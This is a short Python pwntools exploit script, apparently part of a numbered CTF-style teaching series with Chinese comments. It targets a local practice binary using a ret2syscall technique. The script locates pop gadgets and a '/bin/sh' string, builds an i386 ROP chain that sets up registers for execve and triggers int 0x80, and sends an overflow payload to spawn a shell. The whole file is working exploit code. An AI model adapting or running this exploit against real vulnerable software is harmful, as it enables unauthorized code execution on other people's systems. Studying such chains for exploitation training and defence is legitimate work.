#!/usr/bin/env python3
"""案例 3 ret2syscall：程序里没有 system，但静态链接进来大量 gadget，
且 .rodata 中有 "/bin/sh"。按 i386 调用约定配好 execve 的寄存器后 int 0x80。"""
import common
from pwn import log, p32


def run():
    elf = common.load("ret2syscall")
    g = common.gadgets(
        elf,
        ("pop_eax", ["pop eax", "ret"]),
        ("pop_edx_ecx_ebx", ["pop edx", "pop ecx", "pop ebx", "ret"]),
        ("int_0x80", ["int 0x80"]),
    )
    binsh = next(elf.search(b"/bin/sh"))
    log.info("/bin/sh = %#x", binsh)

    chain = [
        g["pop_eax"], 0xB,                       # eax = SYS_execve
        g["pop_edx_ecx_ebx"], 0, 0, binsh,       # edx = ecx = 0, ebx = "/bin/sh"
        g["int_0x80"],
    ]
    payload = b"A" * common.RET_OFFSET + b"".join(p32(x) for x in chain)
    log.info("payload %d 字节，ROP 链 %d 项", len(payload), len(chain))

    io = common.spawn("ret2syscall")
    io.sendlineafter(b"plan to do?", payload)
    common.pwned(io, "ret2syscall")


if __name__ == "__main__":
    common.run(run)
